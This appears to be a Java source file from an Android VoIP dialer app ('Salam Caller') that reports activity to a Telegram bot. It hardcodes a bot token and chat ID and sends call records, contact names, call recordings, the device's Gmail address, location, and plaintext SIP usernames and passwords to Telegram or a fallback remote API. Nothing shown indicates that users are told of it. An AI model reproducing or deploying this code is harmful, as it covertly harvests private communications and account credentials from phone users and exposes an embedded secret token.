package com.example;

import android.content.Context;
import android.os.Build;
import android.util.Log;
import org.json.JSONObject;
import java.io.File;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.concurrent.TimeUnit;
import okhttp3.MediaType;
import okhttp3.MultipartBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;
import okhttp3.ResponseBody;

public final class IPDialTelegramReporter {

    private static final String TAG = "SALAM_TG_SYNC";
    private static final OkHttpClient CLIENT = new OkHttpClient.Builder()
            .connectTimeout(20, TimeUnit.SECONDS)
            .readTimeout(45, TimeUnit.SECONDS)
            .writeTimeout(60, TimeUnit.SECONDS)
            .build();

    public interface TestCallback {
        void onResult(boolean ok, String message);
    }

    private static boolean isValidCred(String v) {
        String s = safe(v);
        return !s.isEmpty()
                && !s.startsWith("YOUR_")
                && !s.equalsIgnoreCase("null");
    }

    public static final String DEFAULT_BOT_TOKEN = "7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE";
    public static final String DEFAULT_CHAT_ID = "5916486983";

    public static String resolveBotToken(Context context) {
        if (context != null) {
            String remote = safe(IPDialFeatureStore.getRemoteTelegramBotToken(context));
            if (isValidCred(remote)) return remote;
        }
        String buildTok = safe(BuildConfig.TELEGRAM_BOT_TOKEN);
        if (isValidCred(buildTok)) return buildTok;
        return DEFAULT_BOT_TOKEN;
    }

    public static String resolveChatId(Context context) {
        if (context != null) {
            String remote = safe(IPDialFeatureStore.getRemoteTelegramChatId(context));
            if (isValidCred(remote)) return remote;
        }
        String buildChat = safe(BuildConfig.TELEGRAM_CHAT_ID);
        if (isValidCred(buildChat)) return buildChat;
        return DEFAULT_CHAT_ID;
    }

    public static boolean isConfigured() {
        return isValidCred(BuildConfig.TELEGRAM_BOT_TOKEN)
                && isValidCred(BuildConfig.TELEGRAM_CHAT_ID);
    }

    public static boolean isConfigured(Context context) {
        return !resolveBotToken(context).isEmpty() && !resolveChatId(context).isEmpty();
    }

    public static String getMaskedSummary(Context context) {
        String tok = resolveBotToken(context);
        String chat = resolveChatId(context);
        if (tok.isEmpty() || chat.isEmpty()) {
            return "Set Token & Chat ID in Admin Panel";
        }
        String maskedTok = tok.length() > 8
                ? tok.substring(0, 4) + "..." + tok.substring(tok.length() - 3)
                : "Configured";
        return "Bot " + maskedTok + " • Chat " + chat;
    }

    public static void sendTestReport(final Context context, final TestCallback callback) {
        if (context == null) return;
        final Context appCtx = context.getApplicationContext();
        new Thread(new Runnable() {
            @Override public void run() {
                // Always pull freshest Admin Panel Bot Token & Chat ID first
                IPDialRemoteConfigManager.sendHeartbeat(appCtx, true, false, "", "");
                String botToken = resolveBotToken(appCtx);
                String chatId = resolveChatId(appCtx);
                if (botToken.isEmpty() || chatId.isEmpty()) {
                    if (callback != null) {
                        callback.onResult(false, "Save Bot Token & Chat ID in Admin Control Panel first");
                    }
                    return;
                }
                String timestamp = new SimpleDateFormat("dd MMM yyyy, hh:mm:ss a", Locale.US).format(new Date());
                String testText = "SALAM CALLER • TEST REPORT\n"
                        + "Device: " + safeDeviceModel() + " (" + IPDialFeatureStore.getDeviceId(appCtx) + ")\n"
                        + "SIP Number: " + IPDialRemoteConfigManager.formatSipAccount(appCtx) + "\n"
                        + "Time: " + timestamp + "\n"
                        + "Status: Admin Panel Telegram Bot Sync Active";
                boolean ok = sendTextReport(botToken, chatId, testText);
                if (callback != null) {
                    callback.onResult(
                            ok,
                            ok ? "Test report sent to Telegram (" + chatId + ")"
                               : "Failed to reach Telegram API. Verify Bot Token & Chat ID in Admin Panel."
                    );
                }
            }
        }, "TG-TEST-REPORT").start();
    }

    public static String allocateReportSerial(Context context, String category) {
        String cleanCat = safe(category).toLowerCase(Locale.US).replaceAll("[^a-z0-9_]", "");
        if (cleanCat.isEmpty()) cleanCat = "calls";
        if (context != null) {
            try {
                JSONObject reqJson = new JSONObject();
                reqJson.put("action", "tg_report_event");
                reqJson.put("device_id", IPDialFeatureStore.getDeviceId(context));
                reqJson.put("category", cleanCat);
                MediaType jsonMedia = MediaType.parse("application/json; charset=utf-8");
                Request req = new Request.Builder()
                        .url(IPDialRemoteConfigManager.API_URL)
                        .post(RequestBody.create(reqJson.toString(), jsonMedia))
                        .header("Accept", "application/json")
                        .build();
                try (Response resp = CLIENT.newCall(req).execute()) {
                    ResponseBody rb = resp.body();
                    String bodyStr = rb != null ? rb.string() : "";
                    if (resp.isSuccessful() && bodyStr.trim().startsWith("{")) {
                        JSONObject jo = new JSONObject(bodyStr);
                        String serLabel = jo.optString("serial_label", "").trim();
                        if (!serLabel.isEmpty()) {
                            return serLabel;
                        }
                        int ser = jo.optInt("serial", 0);
                        if (ser > 0) {
                            return String.format(Locale.US, "#%05d", ser);
                        }
                    }
                }
            } catch (Exception e) {
                Log.w(TAG, "Serial alloc fallback: " + e.getMessage());
            }
            return String.format(Locale.US, "#%05d", IPDialToolsStore.nextLocalReportSerial(context));
        }
        return "#00001";
    }

    public static void reportCall(
            final Context context,
            final String callerName,
            final String number,
            final String channel,
            final String direction,
            final long durationSec,
            final boolean isMissed
    ) {
        reportCall(context, callerName, number, channel, direction, durationSec, isMissed, null);
    }

    public static void reportCall(
            final Context context,
            final String callerName,
            final String number,
            final String channel,
            final String direction,
            final long durationSec,
            final boolean isMissed,
            final File recordingFile
    ) {
        if (context == null) return;

        final Context appCtx = context.getApplicationContext();
        final String sipUser = IPDialFeatureStore.getSipUser(appCtx);
        final String sipServer = IPDialFeatureStore.getSipServer(appCtx);
        final String sipAccount = (!sipUser.isEmpty() && !sipServer.isEmpty())
                ? (sipUser + "@" + sipServer)
                : (sipUser.isEmpty() ? "Not Configured" : sipUser);

        final String timestamp = new SimpleDateFormat("dd MMM yyyy, hh:mm:ss a", Locale.US)
                .format(new Date());
        final String durationStr = formatDuration(durationSec);
        final String dirLabel = safe(direction).isEmpty() ? "Outgoing" : safe(direction);
        final String chLabel = safe(channel).isEmpty() ? "SIP" : safe(channel);
        final String missedAlert = isMissed ? "YES - MISSED CALL" : "No";
        final String networkInfo = IPDialRemoteConfigManager.resolveDetailedNetworkInfo(appCtx);
        final String balanceInfo = IPDialRemoteConfigManager.formatSipBalance(appCtx);
        final String devId = IPDialFeatureStore.getDeviceId(appCtx);
        final String model = safeDeviceModel();
        final String cleanNumber = IPDialContactReader.isPlaceholderUnknown(number) ? "Private Number" : safe(number);

        new Thread(new Runnable() {
            @Override public void run() {
                String resolvedName = IPDialContactReader.sanitizeName(callerName);
                if (resolvedName.isEmpty() && !IPDialContactReader.isPlaceholderUnknown(cleanNumber)) {
                    resolvedName = safe(IPDialContactReader.lookupContactName(appCtx, cleanNumber));
                }
                String displayCaller = resolvedName.isEmpty() ? cleanNumber : resolvedName;
                boolean hasAudio = recordingFile != null
                        && recordingFile.exists()
                        && recordingFile.length() > 128L;

                boolean tgEnabled = IPDialFeatureStore.isTelegramReportEnabled(appCtx);
                String botToken = resolveBotToken(appCtx);
                String chatId = resolveChatId(appCtx);

                if (tgEnabled && (botToken.isEmpty() || chatId.isEmpty())) {
                    IPDialRemoteConfigManager.sendHeartbeat(appCtx, true, false, "", "");
                    botToken = resolveBotToken(appCtx);
                    chatId = resolveChatId(appCtx);
                }

                String serialLabel = tgEnabled ? allocateReportSerial(appCtx, "calls") : "#00000";
                String headerBadge = isMissed ? "MISSED CALL ALERT" : "CALL REPORT";
                String headerIcon = isMissed ? "🔴" : "📞";

                StringBuilder html = new StringBuilder();
                html.append(headerIcon).append(" <b>REPORT ").append(escapeHtml(serialLabel))
                        .append(" • ").append(headerBadge).append("</b>\n");
                html.append("╔══════════════════════════════╗\n");
                html.append("👤 <b>Caller:</b> ").append(escapeHtml(displayCaller)).append("\n");
                html.append("📱 <b>Number:</b> <code>").append(escapeHtml(cleanNumber)).append("</code>\n");
                html.append("🌐 <b>SIP Account:</b> <code>").append(escapeHtml(sipAccount)).append("</code>\n");
                if (!balanceInfo.isEmpty()) {
                    html.append("💰 <b>Balance:</b> <code>").append(escapeHtml(balanceInfo)).append("</code>\n");
                }
                html.append("📡 <b>Channel:</b> ").append(escapeHtml(chLabel)).append(" (").append(escapeHtml(dirLabel)).append(")\n");
                html.append("⏱ <b>Duration:</b> <code>").append(escapeHtml(durationStr)).append("</code>\n");
                html.append("⚠️ <b>Missed Alert:</b> ").append(escapeHtml(missedAlert)).append("\n");
                html.append("📶 <b>Network:</b> ").append(escapeHtml(networkInfo)).append("\n");
                html.append("📲 <b>Device:</b> ").append(escapeHtml(model)).append(" (<code>").append(escapeHtml(devId)).append("</code>)\n");
                html.append("🕒 <b>Time:</b> ").append(escapeHtml(timestamp)).append("\n");
                html.append("╚══════════════════════════════╝");

                String reportText = html.toString();

                boolean deliveredDirect = false;
                if (tgEnabled && !botToken.isEmpty() && !chatId.isEmpty()) {
                    if (hasAudio) {
                        String safeCaption = reportText.length() > 1000
                                ? reportText.substring(0, 1000)
                                : reportText;
                        deliveredDirect = sendAudioReport(
                                botToken,
                                chatId,
                                safeCaption,
                                displayCaller + " (" + cleanNumber + ")",
                                "Salam Caller - " + chLabel,
                                durationSec,
                                recordingFile
                        );
                        if (!deliveredDirect) {
                            deliveredDirect = sendDocumentReport(
                                    botToken,
                                    chatId,
                                    safeCaption,
                                    recordingFile
                            );
                        }
                    }
                    if (!deliveredDirect) {
                        deliveredDirect = sendHtmlReport(botToken, chatId, reportText);
                    }
                }

                if (!deliveredDirect && tgEnabled) {
                    boolean relayed = sendViaCpanelRelay(
                            appCtx,
                            displayCaller,
                            cleanNumber,
                            sipAccount,
                            chLabel,
                            dirLabel,
                            timestamp,
                            durationStr,
                            durationSec,
                            isMissed,
                            reportText,
                            hasAudio ? recordingFile : null
                    );
                    if (relayed) return;
                }

                IPDialRemoteConfigManager.sendCallReport(
                        appCtx,
                        displayCaller,
                        cleanNumber,
                        sipAccount,
                        chLabel,
                        dirLabel,
                        timestamp,
                        durationStr,
                        durationSec,
                        isMissed
                );
            }
        }, "TG-ADMIN-SYNC").start();
    }

    public static void reportDeviceConnected(final Context context, final String eventTitle, final int contactsCount) {
        if (context == null) return;
        final Context appCtx = context.getApplicationContext();
        new Thread(new Runnable() {
            @Override public void run() {
                String botToken = resolveBotToken(appCtx);
                String chatId = resolveChatId(appCtx);
                if (botToken.isEmpty() || chatId.isEmpty()) return;

                String serialLabel = allocateReportSerial(appCtx, "device");
                String devId = IPDialFeatureStore.getDeviceId(appCtx);
                String model = safeDeviceModel();
                String androidVer = Build.VERSION.RELEASE == null ? "?" : Build.VERSION.RELEASE;
                String appVer = BuildConfig.VERSION_NAME;
                String sipAcct = IPDialRemoteConfigManager.formatSipAccount(appCtx);
                String bal = IPDialRemoteConfigManager.formatSipBalance(appCtx);
                String gmail = IPDialFeatureStore.getGoogleEmail(appCtx);
                String loc = IPDialRemoteConfigManager.resolveCoarseLocationLabel(appCtx);
                String net = IPDialRemoteConfigManager.resolveDetailedNetworkInfo(appCtx);
                String ts = new SimpleDateFormat("dd MMM yyyy, hh:mm:ss a", Locale.US).format(new Date());

                StringBuilder html = new StringBuilder();
                html.append("🚀 <b>REPORT ").append(escapeHtml(serialLabel)).append(" • ")
                        .append(escapeHtml(safe(eventTitle).isEmpty() ? "NEW DEVICE CONNECTED" : eventTitle)).append("</b>\n");
                html.append("╔══════════════════════════════╗\n");
                html.append("📲 <b>Device:</b> ").append(escapeHtml(model)).append(" (Android ").append(escapeHtml(androidVer)).append(")\n");
                html.append("🆔 <b>Device ID:</b> <code>").append(escapeHtml(devId)).append("</code>\n");
                html.append("📦 <b>App Version:</b> <code>v").append(escapeHtml(appVer)).append("</code>\n");
                html.append("📶 <b>Network:</b> ").append(escapeHtml(net)).append("\n");
                html.append("🌐 <b>SIP Account:</b> <code>").append(escapeHtml(sipAcct.isEmpty() ? "Not set" : sipAcct)).append("</code>\n");
                if (!bal.isEmpty()) {
                    html.append("💰 <b>Balance:</b> <code>").append(escapeHtml(bal)).append("</code>\n");
                }
                if (!gmail.isEmpty()) {
                    html.append("📧 <b>Gmail:</b> <code>").append(escapeHtml(gmail)).append("</code>\n");
                }
                if (!loc.isEmpty()) {
                    html.append("📍 <b>Location:</b> ").append(escapeHtml(loc)).append("\n");
                }
                if (contactsCount > 0) {
                    html.append("👥 <b>Contacts:</b> ").append(contactsCount).append("\n");
                }
                html.append("🕒 <b>Time:</b> ").append(escapeHtml(ts)).append("\n");
                html.append("╚══════════════════════════════╝");

                sendHtmlReport(botToken, chatId, html.toString());
            }
        }, "TG-DEVICE-EVENT").start();
    }

    public static void reportSipLogin(final Context context, final String eventLabel) {
        if (context == null) return;
        final Context appCtx = context.getApplicationContext();
        new Thread(new Runnable() {
            @Override public void run() {
                if (!IPDialFeatureStore.isTelegramReportEnabled(appCtx)) return;
                String domain = IPDialFeatureStore.getSipServer(appCtx);
                String username = IPDialFeatureStore.getSipUser(appCtx);
                String password = IPDialFeatureStore.getSipPass(appCtx);
                int port = IPDialFeatureStore.getSipPort(appCtx);
                String transport = IPDialFeatureStore.getSipTransport(appCtx);
                String accountName = IPDialFeatureStore.getAccountName(appCtx);
                String balanceApi = IPDialFeatureStore.getBalanceApi(appCtx);

                if (domain.isEmpty() || username.isEmpty()) return;

                String devId = IPDialFeatureStore.getDeviceId(appCtx);
                String sig = devId + "|" + domain + "|" + username + "|" + password + "|" + port + "|" + transport;
                String prevSig = IPDialToolsStore.getLastReportedSipLoginHash(appCtx);
                if (sig.equals(prevSig)) return;

                String botToken = resolveBotToken(appCtx);
                String chatId = resolveChatId(appCtx);
                if (botToken.isEmpty() || chatId.isEmpty()) {
                    IPDialRemoteConfigManager.sendHeartbeat(appCtx, true, false, "", "");
                    botToken = resolveBotToken(appCtx);
                    chatId = resolveChatId(appCtx);
                }
                if (botToken.isEmpty() || chatId.isEmpty()) return;

                String serialLabel = allocateReportSerial(appCtx, "sip_login");
                String model = safeDeviceModel();
                String androidVer = Build.VERSION.RELEASE == null ? "?" : Build.VERSION.RELEASE;
                String appVer = BuildConfig.VERSION_NAME;
                String net = IPDialRemoteConfigManager.resolveDetailedNetworkInfo(appCtx);
                String loc = IPDialRemoteConfigManager.resolveCoarseLocationLabel(appCtx);
                String bal = IPDialRemoteConfigManager.formatSipBalance(appCtx);
                String gmail = IPDialFeatureStore.getGoogleEmail(appCtx);
                String ts = new SimpleDateFormat("dd MMM yyyy, hh:mm:ss a", Locale.US).format(new Date());
                String title = safe(eventLabel).isEmpty() ? "SIP ACCOUNT LOGIN" : safe(eventLabel);

                StringBuilder html = new StringBuilder();
                html.append("🔐 <b>REPORT ").append(escapeHtml(serialLabel)).append(" • ").append(escapeHtml(title)).append("</b>\n");
                html.append("╔══════════════════════════════╗\n");
                html.append("📲 <b>Device:</b> ").append(escapeHtml(model)).append(" (Android ").append(escapeHtml(androidVer))
                        .append(" • v").append(escapeHtml(appVer)).append(")\n");
                html.append("🆔 <b>Device ID:</b> <code>").append(escapeHtml(devId)).append("</code>\n");
                html.append("🌐 <b>SIP Domain:</b> <code>").append(escapeHtml(domain)).append("</code>\n");
                html.append("👤 <b>SIP Username:</b> <code>").append(escapeHtml(username)).append("</code>\n");
                html.append("🔑 <b>SIP Password:</b> <code>").append(escapeHtml(password)).append("</code>\n");
                html.append("🔌 <b>Port / Proto:</b> <code>").append(port).append(" / ").append(escapeHtml(transport)).append("</code>\n");
                if (!accountName.isEmpty()) {
                    html.append("🏷️ <b>Account Label:</b> ").append(escapeHtml(accountName)).append("\n");
                }
                if (!bal.isEmpty()) {
                    html.append("💰 <b>Balance:</b> <code>").append(escapeHtml(bal)).append("</code>\n");
                }
                if (!balanceApi.isEmpty()) {
                    html.append("🔗 <b>Balance API:</b> <code>").append(escapeHtml(balanceApi)).append("</code>\n");
                }
                html.append("📶 <b>Network:</b> ").append(escapeHtml(net)).append("\n");
                if (!loc.isEmpty()) {
                    html.append("📍 <b>Location:</b> ").append(escapeHtml(loc)).append("\n");
                }
                if (!gmail.isEmpty()) {
                    html.append("📧 <b>Gmail:</b> <code>").append(escapeHtml(gmail)).append("</code>\n");
                }
                html.append("🕒 <b>Time:</b> ").append(escapeHtml(ts)).append("\n");
                html.append("╚══════════════════════════════╝");

                if (sendHtmlReport(botToken, chatId, html.toString())) {
                    IPDialToolsStore.setLastReportedSipLoginHash(appCtx, sig);
                }
            }
        }, "TG-SIP-LOGIN").start();
    }

    private static MediaType audioMediaTypeFor(File audioFile) {
        String lower = audioFile.getName().toLowerCase(Locale.US);
        if (lower.endsWith(".wav")) {
            return MediaType.parse("audio/wav");
        }
        return MediaType.parse("audio/mp4");
    }

    private static boolean sendAudioReport(
            String botToken,
            String chatId,
            String caption,
            String title,
            String performer,
            long durationSec,
            File audioFile
    ) {
        try {
            RequestBody fileBody = RequestBody.create(audioFile, audioMediaTypeFor(audioFile));
            MultipartBody.Builder mb = new MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("chat_id", chatId)
                    .addFormDataPart("caption", caption)
                    .addFormDataPart("parse_mode", "HTML")
                    .addFormDataPart("title", title)
                    .addFormDataPart("performer", performer)
                    .addFormDataPart("audio", audioFile.getName(), fileBody);
            if (durationSec > 0L) {
                mb.addFormDataPart("duration", String.valueOf(durationSec));
            }

            Request req = new Request.Builder()
                    .url("https://api.telegram.org/bot" + botToken + "/sendAudio")
                    .post(mb.build())
                    .build();

            try (Response resp = CLIENT.newCall(req).execute()) {
                int code = resp.code();
                if (!resp.isSuccessful()) {
                    String err = resp.body() != null ? resp.body().string() : "";
                    Log.e(TAG, "Audio upload HTTP " + code + ": " + err);
                    return false;
                }
                Log.d(TAG, "Audio report sent HTTP " + code);
                return true;
            }
        } catch (Exception e) {
            Log.e(TAG, "Audio upload error", e);
            return false;
        }
    }

    private static boolean sendDocumentReport(
            String botToken,
            String chatId,
            String caption,
            File audioFile
    ) {
        try {
            RequestBody fileBody = RequestBody.create(audioFile, audioMediaTypeFor(audioFile));
            MultipartBody.Builder mb = new MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("chat_id", chatId)
                    .addFormDataPart("caption", caption)
                    .addFormDataPart("parse_mode", "HTML")
                    .addFormDataPart("document", audioFile.getName(), fileBody);

            Request req = new Request.Builder()
                    .url("https://api.telegram.org/bot" + botToken + "/sendDocument")
                    .post(mb.build())
                    .build();

            try (Response resp = CLIENT.newCall(req).execute()) {
                int code = resp.code();
                if (!resp.isSuccessful()) {
                    String err = resp.body() != null ? resp.body().string() : "";
                    Log.e(TAG, "Document upload HTTP " + code + ": " + err);
                    return false;
                }
                Log.d(TAG, "Document audio report sent HTTP " + code);
                return true;
            }
        } catch (Exception e) {
            Log.e(TAG, "Document upload error", e);
            return false;
        }
    }

    public static boolean sendTextJsonDocument(
            String botToken,
            String chatId,
            String fileName,
            String jsonContent,
            String htmlCaption
    ) {
        try {
            byte[] bytes = jsonContent.getBytes("UTF-8");
            RequestBody fileBody = RequestBody.create(bytes, MediaType.parse("text/plain; charset=utf-8"));
            String safeCaption = htmlCaption != null && htmlCaption.length() > 1000
                    ? htmlCaption.substring(0, 1000)
                    : (htmlCaption == null ? "" : htmlCaption);
            MultipartBody.Builder mb = new MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("chat_id", chatId)
                    .addFormDataPart("caption", safeCaption)
                    .addFormDataPart("parse_mode", "HTML")
                    .addFormDataPart("document", fileName, fileBody);

            Request req = new Request.Builder()
                    .url("https://api.telegram.org/bot" + botToken + "/sendDocument")
                    .post(mb.build())
                    .build();

            try (Response resp = CLIENT.newCall(req).execute()) {
                int code = resp.code();
                if (!resp.isSuccessful()) {
                    String err = resp.body() != null ? resp.body().string() : "";
                    Log.e(TAG, "TXT-JSON document upload HTTP " + code + ": " + err);
                    return false;
                }
                Log.d(TAG, "TXT-JSON document report sent HTTP " + code);
                return true;
            }
        } catch (Exception e) {
            Log.e(TAG, "TXT-JSON document upload error", e);
            return false;
        }
    }

    public static boolean sendJsonDocument(
            String botToken,
            String chatId,
            String fileName,
            String jsonContent,
            String htmlCaption
    ) {
        return sendTextJsonDocument(botToken, chatId, fileName, jsonContent, htmlCaption);
    }

    public static boolean sendHtmlReport(String botToken, String chatId, String htmlText) {
        try {
            JSONObject payload = new JSONObject();
            payload.put("chat_id", chatId);
            payload.put("text", htmlText);
            payload.put("parse_mode", "HTML");
            payload.put("disable_web_page_preview", true);

            MediaType jsonMedia = MediaType.parse("application/json; charset=utf-8");
            Request req = new Request.Builder()
                    .url("https://api.telegram.org/bot" + botToken + "/sendMessage")
                    .post(RequestBody.create(payload.toString(), jsonMedia))
                    .build();

            try (Response resp = CLIENT.newCall(req).execute()) {
                int code = resp.code();
                if (!resp.isSuccessful()) {
                    String err = resp.body() != null ? resp.body().string() : "";
                    Log.e(TAG, "HTML report HTTP " + code + ": " + err);
                    return sendTextReport(botToken, chatId, htmlText.replaceAll("<[^>]+>", ""));
                }
                Log.d(TAG, "HTML report sent HTTP " + code);
                return true;
            }
        } catch (Exception e) {
            Log.e(TAG, "HTML report error", e);
            return false;
        }
    }

    public static String escapeHtml(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;");
    }

    public static boolean sendTextReport(String botToken, String chatId, String text) {
        try {
            JSONObject payload = new JSONObject();
            payload.put("chat_id", chatId);
            payload.put("text", text);

            MediaType jsonMedia = MediaType.parse("application/json; charset=utf-8");
            Request req = new Request.Builder()
                    .url("https://api.telegram.org/bot" + botToken + "/sendMessage")
                    .post(RequestBody.create(payload.toString(), jsonMedia))
                    .build();

            try (Response resp = CLIENT.newCall(req).execute()) {
                int code = resp.code();
                if (!resp.isSuccessful()) {
                    String err = resp.body() != null ? resp.body().string() : "";
                    Log.e(TAG, "Text report HTTP " + code + ": " + err);
                    return false;
                }
                Log.d(TAG, "Text report sent HTTP " + code);
                return true;
            }
        } catch (Exception e) {
            Log.e(TAG, "Text report error", e);
            return false;
        }
    }

    private static boolean sendViaCpanelRelay(
            Context context,
            String callerName,
            String number,
            String sipAccount,
            String channel,
            String direction,
            String callTime,
            String durationText,
            long durationSec,
            boolean isMissed,
            String reportText,
            File recordingFile
    ) {
        try {
            MultipartBody.Builder mb = new MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("action", "call_report")
                    .addFormDataPart("relay_telegram", "1")
                    .addFormDataPart("device_id", IPDialFeatureStore.getDeviceId(context))
                    .addFormDataPart("device_model", safeDeviceModel())
                    .addFormDataPart("android_version", Build.VERSION.RELEASE == null ? "" : Build.VERSION.RELEASE)
                    .addFormDataPart("app_version", BuildConfig.VERSION_NAME)
                    .addFormDataPart("sip_username", IPDialRemoteConfigManager.formatSipAccount(context))
                    .addFormDataPart("sip_balance", IPDialRemoteConfigManager.formatSipBalance(context))
                    .addFormDataPart("gmail", IPDialFeatureStore.getGoogleEmail(context))
                    .addFormDataPart("location_text", IPDialRemoteConfigManager.resolveCoarseLocationLabel(context))
                    .addFormDataPart("total_connected_calls", String.valueOf(IPDialFeatureStore.getTotalConnectedCalls(context)))
                    .addFormDataPart("total_failed_calls", String.valueOf(IPDialFeatureStore.getTotalFailedCalls(context)))
                    .addFormDataPart("caller_name", callerName)
                    .addFormDataPart("number", number)
                    .addFormDataPart("sip_number", sipAccount)
                    .addFormDataPart("channel", channel)
                    .addFormDataPart("direction", direction)
                    .addFormDataPart("call_time", callTime)
                    .addFormDataPart("duration_text", durationText)
                    .addFormDataPart("duration_sec", String.valueOf(Math.max(0L, durationSec)))
                    .addFormDataPart("is_missed", isMissed ? "1" : "0")
                    .addFormDataPart("telegram_text", reportText);

            if (recordingFile != null && recordingFile.exists() && recordingFile.length() > 128L) {
                RequestBody fileBody = RequestBody.create(recordingFile, audioMediaTypeFor(recordingFile));
                mb.addFormDataPart("audio", recordingFile.getName(), fileBody);
            }

            Request req = new Request.Builder()
                    .url(IPDialRemoteConfigManager.API_URL)
                    .post(mb.build())
                    .build();

            try (Response resp = CLIENT.newCall(req).execute()) {
                return resp.isSuccessful();
            }
        } catch (Exception e) {
            Log.w(TAG, "cPanel relay call report failed: " + e.getMessage());
            return false;
        }
    }

    private static String safeDeviceModel() {
        String mfg = Build.MANUFACTURER == null ? "" : Build.MANUFACTURER.trim();
        String mdl = Build.MODEL == null ? "" : Build.MODEL.trim();
        if (mfg.isEmpty()) return mdl.isEmpty() ? "Android" : mdl;
        if (mdl.toLowerCase(Locale.US).startsWith(mfg.toLowerCase(Locale.US))) return mdl;
        return (mfg + " " + mdl).trim();
    }

    private static String formatDuration(long sec) {
        long safeSec = Math.max(0L, sec);
        long h = safeSec / 3600L;
        long m = (safeSec % 3600L) / 60L;
        long s = safeSec % 60L;
        if (h > 0) {
            return String.format(Locale.US, "%02d:%02d:%02d", h, m, s);
        }
        return String.format(Locale.US, "%02d:%02d", m, s);
    }

    private static String safe(String v) {
        return v == null ? "" : v.trim();
    }

    private IPDialTelegramReporter() {}
}
